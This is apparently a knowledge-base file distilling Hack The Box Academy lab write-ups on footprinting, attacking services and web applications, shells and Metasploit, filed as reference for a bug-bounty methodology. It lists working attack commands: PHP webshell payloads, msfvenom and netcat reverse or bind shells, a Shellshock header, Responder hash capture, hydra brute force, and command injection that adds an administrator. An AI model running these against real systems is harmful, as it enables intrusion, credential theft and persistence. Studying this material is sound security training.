# HTB Academy — footprinting, services, common applications, shells

> Paraphrased source notes distilled 2026-12-15 from https://3bdo-fathi.github.io (mirror: `knowledge/3bdo-fathi/`). Part of skill `bb-hunt-methodology`; the Floor (`SYSTEM-PROMPT.md §1`) outranks every line here, and `SKILL.md §4` lists the standing overrides. Each `## Bucket summary` ends with the **floor flags** for this file — those items are reference-only. Techniques are leads for hypotheses, never evidence; prove on-target and pass the 8-gate.

## HTB Labs Part 11 — Attacking Common Applications
source: https://3bdo-fathi.github.io/posts/htb-academy-part-11-attacking-common-applications/  ·  file: knowledge/3bdo-fathi/htb-academy/htb-academy-part-11-attacking-common-applications.md
relevance: web-bb-core
### Topics (complete)
- Application discovery/triage: nmap web-port sweep -> EyeWitness / Aquatone screenshot reports (ew.db, "Pages by Similarity" clustering)
- CMS enumeration: dirbuster tree view for exposed dirs/flag files; WordPress plugin discovery from page source + readme.txt version; vhost setup via /etc/hosts
- Attacking WordPress: wpscan user enum + xmlrpc password attack; admin Theme Editor -> PHP into 404.php => RCE; Metasploit wp_admin_shell_upload (author's attempt failed)
- Joomla: version via /administrator/manifests/files/joomla.xml; joomla-bruteforce; template-style PHP edit => RCE; CVE-2019-10945 admin dir traversal
- Drupal: version via CHANGELOG.txt; Drupalgeddon (CVE-2014-3704) admin-user creation; enable PHP filter module + page with PHP => RCE
- Tomcat: version via /docs/; /manager/html roles (admin-gui, admin-script); tomcat_mgr_login brute force; WAR upload with msfvenom jsp_shell_reverse_tcp
- Jenkins: default admin:admin, version in Manage Jenkins > About; /script Groovy console => command exec
- Splunk: unauth version leak (Help > About), custom app tar.gz upload with reverse-shell script => RCE (Windows)
- PRTG: version in banner/EyeWitness; default prtgadmin:Password123; notification "Execute Program" parameter injection => add admin user / reverse shell (CVE-2018-9276 family)
- osTicket: agent login with leaked creds, read other customer's ticket (credential sent in ticket thread)
- GitLab: open registration lets you read /help for version; explore public/internal projects for secrets (phpunit_pgsql.xml db_password); user enumeration script; authenticated RCE for <13.10.3 (CVE-2021-22205-class exiftool/import chain, exploit script)
- Tomcat CGI (CVE-2019-0232): fuzz /cgi/FUZZ.bat, `?&dir` arg injection, PATH stripped so use full path + URL-encode `:` `\`
- Shellshock via /cgi-bin/*.cgi (User-Agent payload)
- Thick clients: Restart-OracleService.exe dropper analysed with Procmon/x64dbg/de4dot/dnSpy; fatty-client.jar repack (beans.xml port edit, strip signature files, jar -cmf), JD-GUI source review, path-traversal/SQLi hints in the Notes/FileBrowser features (section left incomplete by author)
- ColdFusion: ports 8500/5500, /CFIDE/administrator, searchsploit adobe coldfusion -> 50057.py (CVE-2009-2265) RCE
- IIS tilde (8.3 short name) enumeration: IIS-ShortName-Scanner then wordlist grep of the 6-char prefix + gobuster -x .aspx,.asp
- LDAP injection login bypass with `*` wildcard
- Web mass assignment: hidden `active` parameter on register decides account approval (source review of app.py)
- Apps connecting to services: debugging ELF in gdb, breakpoint on SQLDriverConnect to read DB creds (SA user)
- Other notable apps: Oracle WebLogic 12.2.1.3 /console, CVE-2020-14882 admin-console path-traversal RCE (Metasploit module), CVE-2023-21839 attempted
- Capstones: Tomcat 9.0.0.M1 via cgi cmd.bat (windows/http/tomcat_cgi_cmdlineargs); vhost fuzz with ffuf + GitLab public project leaking Nagios XI admin password; Nagios XI 5.7.5 RCE CVE-2021-25297; hardcoded DB password in .NET DLL (strings with spaced chars / dnSpy)
- Defense/MITRE/CWE boilerplate (T1190, T1212, T1505.003; CWE-20/284/306)
### Techniques, checks & commands
- Triage sweep: `nmap -p 80,443,8000,8080,8180,8888,10000 --open -oA web_discovery <host>`; `eyewitness --web -x web_discovery.xml -d outdir`; `cat web_discovery.xml | ./aquatone -nmap` (needs Chrome installed); aquatone report groups pages by similarity so odd apps stand out.
- Vhost discovery: `ffuf -w subdomains-top1million-5000.txt -u http://IP -H "Host: FUZZ.domain" -mc 200 -fs 0`; when every vhost returns the same page, add a line/size filter (-fl N / -fs N) instead of status filter. Then add found names to /etc/hosts.
- WordPress: plugin names from `curl -s http://site/?p=1 | grep plugin`; version from `/wp-content/plugins/<p>/readme.txt` "Stable tag"; `wpscan --url U --enumerate --api-token T` (vuln DB needs API token; redirect output to file to save quota); `wpscan --password-attack xmlrpc -t 20 -U user -P rockyou.txt --url U`; admin theme editor edit `404.php` adding `system($_GET[0]);` then `/wp-content/themes/<theme>/404.php?0=id`. Signal: command output in response.
- Joomla: `curl -s http://T/administrator/manifests/files/joomla.xml | xmllint --format -` (use the `<version>` of Joomla, not the xml schema version); default admin creds admin:admin on lab; brute with `joomla-brute.py -u URL -w wordlist -usr admin`; template style editor -> PHP file => RCE; CVE-2019-10945 PoC lists directories through admin media-manager traversal (`--dir /`).
- Drupal: `curl -s http://T/CHANGELOG.txt | grep -m2 ""`; Drupalgeddon-1 (7.x < 7.32) `drupalgeddon.py -t URL -u user -p pass` creates admin; then enable "PHP filter", grant PHP code format, create basic page with `<?php system($_GET['x']); ?>`, request /node/N?x=cmd and grep output out of the HTML.
- Tomcat: `/docs/` reveals version; `/manager/html` brute with msf `scanner/http/tomcat_mgr_login` (set VHOST, RPORT, STOP_ON_SUCCESS); WAR payload `msfvenom -p java/jsp_shell_reverse_tcp LHOST=.. LPORT=.. -f war > backup.war`, deploy via manager, request /backup/. Note: `find` works in the netcat shell, not a webshell.
- Tomcat CGI (<=9.0.17 Windows, enableCmdLineArguments + CGI servlet): `ffuf -w common.txt -u http://T:8080/cgi/FUZZ.bat` (also .cmd); inject `welcome.bat?&dir`; if `set` shows PATH missing call binaries by full path `&c%3A%5Cwindows%5Csystem32%5Cwhoami.exe`; msf `windows/http/tomcat_cgi_cmdlineargs` with TARGETURI /cgi/<name>.bat.
- Jenkins: login admin:admin lab default; `/script` Groovy: `def cmd='id'; def sout=new StringBuffer(),serr=new StringBuffer(); def proc=cmd.execute(); proc.consumeProcessOutput(sout,serr); proc.waitForOrKill(1000); println sout`.
- Splunk: `https://T:8000`, Help > About for version unauth; malicious app = tar.gz of a dir with default/inputs.conf + script (reverse_shell_splunk repo) uploaded via Apps > Install app from file; listener first.
- PRTG: Account Settings > Notifications > Execute Program with demo script `Demo exe notification - outfile.ps1` and parameter `test.txt;net user x P /add;net localgroup administrators x /add` (command injection through parameter); trigger with "Send test notification". Reverse shell variant puts a PowerShell TCPClient one-liner in the parameter.
- osTicket: agents authenticate at /scp; leaked creds (breach lists) work; read tickets of other users for sent secrets; customer portal and agent portal are separate logins.
- GitLab: register an account (if open) -> /help shows version; Explore > projects (public + internal) and grep configs/CI files for passwords; user enumeration script hits /users/<name> or sign-up check and greps "exists" (wordlist cirt-default-usernames.txt); version <13.10.3 exploit script runs a reverse shell via authenticated import.
- ColdFusion: nmap -p 1-10000; web on 8500, `/CFIDE/administrator`; `searchsploit adobe coldfusion`, `searchsploit -p 50057`, edit hardcoded lhost/rhost/lport in script, listener, run.
- IIS tilde: `java -jar iis_shortname_scanner.jar 0 5 http://T/` (run from its release dir); take the 6-char prefix + ~1, build candidates `egrep -r ^transf /usr/share/wordlists/ | sed 's/^[^:]*://' > list.txt`, then `gobuster dir -u URL -w list.txt -x .aspx,.asp`.
- LDAP login bypass: `*` in username/password fields with OpenLDAP behind a form (nmap shows 389 + web).
- Mass assignment: read registration handler; a request parameter present/absent (e.g. `active`) flips an approval flag stored with the account; add the parameter at signup to be auto-approved.
- Shellshock: gobuster `-x cgi` on /cgi-bin/, then `curl -H 'User-Agent: () { :; }; echo; echo; pwd' http://T/cgi-bin/access.cgi`; zero-length 200 CGI is a candidate.
- WebLogic: nmap shows 7001 + T3; /console -> /login/LoginForm.jsp footer shows exact version; CVE-2020-14882 (encoded `..;/` or `%2e%2e` path traversal to console portlet -> unauth admin -> code exec) via Metasploit module weblogic_admin_handle_rce; use forward slashes in meterpreter paths.
- Hardcoded creds hunting: .NET DLL: `strings -e l`/search UTF-16 spaced letters ("p a s s w o r d") or dnSpy; ELF: gdb `set disassembly-flavor intel`, `disas main`, break on SQLDriverConnect to read connection string; dropper analysis: Procmon filters on Temp dir, keep temp files by blocking deletion, base64 -> exe, dump RW memory region in x64dbg, de4dot, dnSpy.
- Java thick client repack: unzip jar, edit beans.xml host/port, delete META-INF *.RSA/*.SF, `jar -cmf META-INF/MANIFEST.MF new.jar *`; decompile with JD-GUI to see protocol handlers.
### Maps to
- methodology/cards/tech/wordpress.md, joomla.md, drupal.md, drupal-rce.md, tomcat.md, adobe-coldfusion.md, iis-internet-information-services.md, debug-and-admin-endpoints.md, jira.md (peer app), vuln/cgi.md, vuln/ldap-injection.md, vuln/mass-assignment-cwe-915.md, vuln/file-upload.md; skills tech-cms-apps, tech-java-jvm, tech-dotnet-iis, rce, web-fuzzing, subdomain

## HTB Labs Part 4 — Footprinting
source: https://3bdo-fathi.github.io/posts/htb-academy-part-4-footprinting/  ·  file: knowledge/3bdo-fathi/htb-academy/htb-academy-part-4-footprinting.md
relevance: infra-internal
### Topics (complete)
- FTP banner and anonymous login; SMB share enum (smbclient, enum4linux-ng, crackmapexec, rpcclient netshareenumall); NFS showmount/mount; DNS ns/AXFR/brute (dig, dnsrecon); SMTP banner + user enum; IMAP/POP3 nmap cert info + curl/openssl s_client sessions; SNMP community brute + snmpwalk; MySQL, MSSQL (ntlm-info script, mssqlclient.py -windows-auth), Oracle TNS (skipped), IPMI hash dump + hashcat -m 7300; capstone FTP-on-2121 with ssh key retrieval; Medium lab (NFS ticket -> creds -> RDP -> SMB share -> sa password reused for Administrator -> SQL); Hard lab (UDP snmp community "backup" -> creds -> IMAP mail holding id_rsa -> ssh -> bash history -> mysql)
### Techniques, checks & commands
- Banner grab: `nc -nv IP 21`; anonymous ftp: user `anonymous`, empty password. `nmap -sV -p139,445`; `smbclient -N -L //IP`; `smbclient //IP/share -N`; per-share accessibility loop with `smbclient -N -c exit`; `crackmapexec smb IP --shares -u '' -p ''` (Remark column holds custom banner); `rpcclient -U "" -N IP` then `netshareenumall` (path reveals backing directory).
- NFS: `showmount -e IP`; `sudo mount -t nfs IP:/share /mnt/x`; look at small non-empty files among empty ones (credentials in tickets).
- DNS: `dig ns domain @IP`; `dig axfr domain @IP` then repeat AXFR on every discovered subdomain zone; `dnsrecon -d sub.domain -D fierce-hostlist.txt -t brt -n IP`.
- SMTP: `nmap -sC -sV -p25`; msf `scanner/smtp/smtp_enum` with USER_FILE; smtp-user-enum -M RCPT.
- IMAP/POP3: `nmap -sV -sC -p110,143,993,995` exposes cert commonName/organizationName (internal FQDN leak); `curl -k 'imaps://IP' --user u:p -v`; `openssl s_client -connect IP:993` then `1 login u p`, `1 list "" *`, `1 SELECT INBOX`, `1 FETCH 1 BODY[]`.
- SNMP: `onesixtyone -c snmp.txt IP`; `snmpwalk -v2c -c <community> IP [1.3.6.1.2.1.1]`, grep for `@`, HTB, passwords; walk output often has credentials in process args/custom scripts.
- MSSQL: `nmap --script ms-sql-ntlm-info -p1433` (hostname leak); `mssqlclient.py user@IP -windows-auth`; list non-default DBs with `SELECT name FROM sys.databases WHERE name NOT IN (...)`.
- IPMI: msf `auxiliary/scanner/ipmi/ipmi_dumphashes`, `hashcat -m 7300`.
- Password reuse: a service password (sa) tried against Administrator RDP; SQL Server Management Studio with Windows auth after RDP.
- Post-access hygiene: `history` in the shell shows db logins; chmod 600 on stolen id_rsa.
### Maps to
- reference-only for web; recon feeds: methodology/RECON.md port/service fingerprints; vuln/smtp-style items have no web card; skill subdomain (AXFR), tech-infra-appliances

## HTB Labs Part 10 — Attacking Common Services
source: https://3bdo-fathi.github.io/posts/htb-academy-part-10-attacking-common-services/  ·  file: knowledge/3bdo-fathi/htb-academy/htb-academy-part-10-attacking-common-services.md
relevance: infra-internal
### Topics (complete)
- Attacking FTP (hydra, ftp on non-standard port 2121); SMB (crackmapexec/smbmap share perms, msf smb_login brute, smbclient get id_rsa); SQL (mssqlclient, xp_dirtree + Responder NTLMv2 capture, hashcat -m 5600, -windows-auth); RDP (restricted admin pass-the-hash registry key DisableRestrictedAdmin); DNS (subbrute against target NS, AXFR on found subzone); email (smtp-user-enum RCPT, hydra pop3, telnet POP3 USER/PASS/LIST/RETR); capstone (SMTP user enum -> hydra smtp -> CoreFTP https file server -> MySQL as fiona -> SELECT INTO OUTFILE webshell in xampp htdocs -> LOAD_FILE); Medium (anon FTP mynotes.txt used as hydra ssh password list); Hard (smb_login brute, mount cifs share, creds file -> hydra rdp, MSSQL IMPERSONATE check, EXECUTE AS LOGIN, linked-server xp_cmdshell enabling via EXECUTE ... AT)
### Techniques, checks & commands
- `hydra -L users.list -P passwords.list ftp://IP:2121 -t 48`; `hydra -l user -P file -f pop3://IP`; `hydra -l simon -P mynotes.txt ssh://IP`; `hydra -l fiona -P creds.txt rdp://IP`.
- `crackmapexec smb IP -u u -p p --shares`; `smbmap -H IP`; `mount -t cifs //IP/home dir -o username=..,password=..` then `find dir -name *.txt`.
- MSSQL: `SELECT distinct b.name FROM sys.server_permissions a INNER JOIN sys.server_principals b ON a.grantor_principal_id=b.principal_id WHERE a.permission_name='IMPERSONATE'`; `EXECUTE AS LOGIN='john'`; `SELECT srvname,isremote FROM sysservers`; `EXECUTE('EXEC sp_configure ''show advanced options'',1; RECONFIGURE;') AT [LINKED]` then same for xp_cmdshell.
- Responder: `sudo responder -I tun0`, trigger `xp_dirtree '\\ATTACKER\share\'` from low-priv SQL login -> NTLMv2 of service account -> hashcat 5600.
- RDP PtH: `reg add HKLM\System\CurrentControlSet\Control\Lsa /t REG_DWORD /v DisableRestrictedAdmin /d 0x0 /f` then `xfreerdp /pth:HASH`.
- MySQL file write webshell (web-relevant): `SELECT "<?php system($_GET['cmd']); ?>" INTO OUTFILE "C:\\xampp\\htdocs\\backdoor.php"`; read files with LOAD_FILE (needs FILE priv, secure_file_priv empty).
- Misc: CoreFTP exposes the same store over https:443 with basic auth; ftp proxies on odd ports (2121, 30021) found by full-port nmap.
### Maps to
- methodology/cards/vuln/sql-injection.md, mysql-injection.md, mssql-injection.md (file-write/linked-server primitives, only when SQLi reaches the DB); skills sqli; otherwise reference-only

## HTB Labs Part 25 — Network Enumeration with Nmap
source: https://3bdo-fathi.github.io/posts/htb-academy-part-25-network-enumeration-with-nmap/  ·  file: knowledge/3bdo-fathi/htb-academy/htb-academy-part-25-network-enumeration-with-nmap.md
relevance: web-bb-support
### Topics (complete)
- OS guess from TTL (128 = Windows); host/port scanning (-p- count open ports, -sV -sC hostname leak); saving results (-oA, xsltproc xml -> html report); service enumeration banner flag on odd high port 31337; NSE (`--script vuln` finds robots.txt/http-enum hints); firewall/IDS evasion labs: decoys (-D RND:5, --disable-arp-ping, -Pn, -e tun0), UDP DNS version via dns-nsid and --max-retries/--host-timeout, source port 53 (`--source-port 53`, ncat --source-port 53) to pass a DNS-only firewall rule
- Defense blueprint / MITRE (T1595.001, T1046, T1018)
### Techniques, checks & commands
- `nmap IP -p- -oA target`; `xsltproc target.xml -o target.html`; `nmap IP -p- -sV -sC` (high-port custom banners); `nmap -p80 -sV --script vuln`; `nmap -sU -p53 -sV --script dns-nsid`; `nmap -sS -Pn -n --disable-arp-ping --packet-trace --source-port 53 -p 50000` then `ncat -nv --source-port 53 IP 50000`.
- Decision rule: filtered port that opens with source port 53 means a rule trusts DNS-sourced traffic.
- Always scan all 65535 ports + UDP top ports; nonstandard web ports hide admin apps.
### Maps to
- methodology/RECON.md (port/service fingerprint step), skills web2-recon, waf-bypass (source-port trick is network-level only)

## HTB Labs Part 2 — File Transfers
source: https://3bdo-fathi.github.io/posts/htb-academy-part-2-file-transfers/  ·  file: knowledge/3bdo-fathi/htb-academy/htb-academy-part-2-file-transfers.md
relevance: infra-internal
### Topics (complete)
- Windows methods (wget from web root, `iwr -uri .. -outfile`, WebClient.DownloadFile over ftp with pyftpdlib); Linux methods (wget, curl, scp, python urllib one-liner); transfer with code (python3 urllib, ruby Net::HTTP); misc (xfreerdp /drive: mount); LOLBins (Start-BitsTransfer); base64/netcat/SSH mentioned in key takeaways, fileless IEX DownloadString
### Techniques, checks & commands
- `python3 -m http.server 8080`; `python3 -m pyftpdlib --port 21`; `iwr -uri http://A:8080/f -outfile f`; `(New-Object Net.WebClient).DownloadFile('ftp://A/f','C:\Users\Public\f')`; `Import-Module bitstransfer; Start-BitsTransfer -Source URL -Destination .\f`; `xfreerdp ... /drive:linux,/path`; `scp f user@IP:/home/user`; ruby/python one-liners for hosts lacking curl/wget.
### Maps to
- reference-only (post-exploitation tooling)

## HTB Labs Part 16 — Shells & Payloads
source: https://3bdo-fathi.github.io/posts/htb-academy-part-16-shells-and-payloads/  ·  file: knowledge/3bdo-fathi/htb-academy/htb-academy-part-16-shells-and-payloads.md
relevance: infra-internal
### Topics (complete)
- Anatomy of a shell (bash vs PowerShell, $PSVersionTable); bind shells (mkfifo + nc listener); reverse shells (revshells.com, target is the client); Metasploit payload delivery (windows/smb/psexec); infiltrating Windows (MS17-010 scanner + ms17_010_psexec); infiltrating Linux (rConfig 3.9.6 vendor logo upload RCE, linux/http/rconfig_vendors_auth_file_upload_rce); Laudanum aspx webshell (edit allowedIps, upload via status page, /files/shell.aspx); Antak (nishang antak.aspx); PHP web shell via file upload with Content-Type changed from application/x-php to image/gif in Burp; capstone with Ligolo pivot to internal hosts
### Techniques, checks & commands
- Bind shell: `rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/bash -i 2>&1 | nc -l IP 4444 > /tmp/f`.
- Web-relevant: upload filter that checks only the multipart `Content-Type` is bypassed by sending image/gif with .php body; ASPX shells (Laudanum, Antak) ship with an IP allow-list and optional creds to edit before upload; verify upload path (e.g. /images/vendor/webshell.php) by requesting it. Benign proof: print a marker rather than a full shell.
- Default creds admin:admin on rConfig login; version in login footer drives exploit choice.
### Maps to
- methodology/cards/vuln/file-upload.md; skills file-upload, rce

## HTB Labs Part 33 — Using the Metasploit Framework
source: https://3bdo-fathi.github.io/posts/htb-academy-part-33-using-the-metasploit-framework/  ·  file: knowledge/3bdo-fathi/htb-academy/htb-academy-part-33-using-the-metasploit-framework.md
relevance: reference-only
### Topics (complete)
- Intro (msfconsole vs Metasploit Pro); modules (search, use N, options, set RHOSTS/LHOST, run/exploit; EternalRomance MS17-010); payloads (Apache Druid exploit, shell + pty.spawn upgrade); sessions (elFinder exploit, background session, local sudo exploit with `set session`); Meterpreter (msfdb init/run, db_nmap, services table, FortiLogger exploit, hashdump/NTLM retrieval, post modules)
### Techniques, checks & commands
- `search "Apache Druid"`, `use 0`, `options`, `set`, `run`; `background`; `set session 1`; `db_nmap -sV -p- -T5 -A IP` then `services`; web-app fingerprint by HTML `<title>` (elFinder) then `search elFinder`; shell upgrade `python3 -c 'import pty; pty.spawn("/bin/bash")'`.
### Maps to
- reference-only (exploit tooling); web fingerprint -> search-by-product habit only

## Bucket summary (htb-infra-a)
- posts covered: 7/7 (Part 11 "Thick Client" fatty-client section is left unfinished by the author; Oracle TNS skipped by author)
- new-card candidates: Jenkins (default creds, /script Groovy console, About version); GitLab (open registration, project secret mining, user enum, import RCE); Splunk (app upload RCE, unauth version leak); PRTG Network Monitor (notification Execute Program param injection); osTicket (agent portal, ticket secret exposure); Oracle WebLogic (/console, CVE-2020-14882); Nagios XI (version in help, CVE-2021-25297); Tomcat CGI CVE-2019-0232 (could extend tomcat card); EyeWitness/Aquatone triage (tool card); thick-client analysis (Java jar repack, .NET dropper) — no matching card
- arsenal candidates: none (all textbook lab material)
- floor flags: Part 11 Splunk/PRTG/Jenkins/Tomcat/WAR/Groovy RCE and Drupalgeddon admin creation, PRTG "net user /add" admin creation, WordPress theme-editor shell are state-changing/persistent — reference-only, prove with benign marker only; Part 10 xp_cmdshell/linked-server enabling, SELECT INTO OUTFILE webshell, Responder capture, hydra brute force, RDP restricted-admin registry change are intrusive/credential-attack steps — reference-only; Part 16/33 bind/reverse shells, EternalBlue/psexec, Ligolo pivoting — reference-only

---

## Completeness-pass additions (2026-12-15)

> Items a second, independent pass found missing from the first distillation (checked against the source posts' headings and command blocks).

###HTB Labs Part 11 — Attacking Common Applications
source: https://3bdo-fathi.github.io/posts/htb-academy-part-11-attacking-common-applications/
- [Tomcat manager roles without credentials] Requesting `curl http://HOST:8180/manager/html | grep role` returns the 401 error page, whose body embeds an example tomcat-users configuration naming the available roles (admin-gui, admin-script). This tells you which role names exist before any brute force. The author notes the example role belongs to a sample user, not necessarily a real account.
- [Hidden-vhost discovery via a GitLab project] In the capstone, a public GitLab "VirtualHost manager" project README used `monitoring` as its example subdomain. Adding that name to /etc/hosts confirmed a third live vhost (Nagios). Rule: read READMEs and docs of internal-tooling repos for example hostnames, then verify each against the target IP.
- [Secrets in commit history] A sibling GitLab project ("Nagios Postgresql") held the admin password in a file shown in its INSTALL commit. Check commit messages and history, not just the current tree, when mining public/internal projects.
- [Nagios XI version path] Version is shown in the Help page (bottom-left) after login. Match it to the RCE module (CVE-2021-25297, version 5.7.5 in the lab). The flag file in the lab was named `<prefix>_flag.txt`, so locate with `find / -path /proc -prune -o -type f -name *flag*.txt 2>/dev/null` rather than assuming the name.
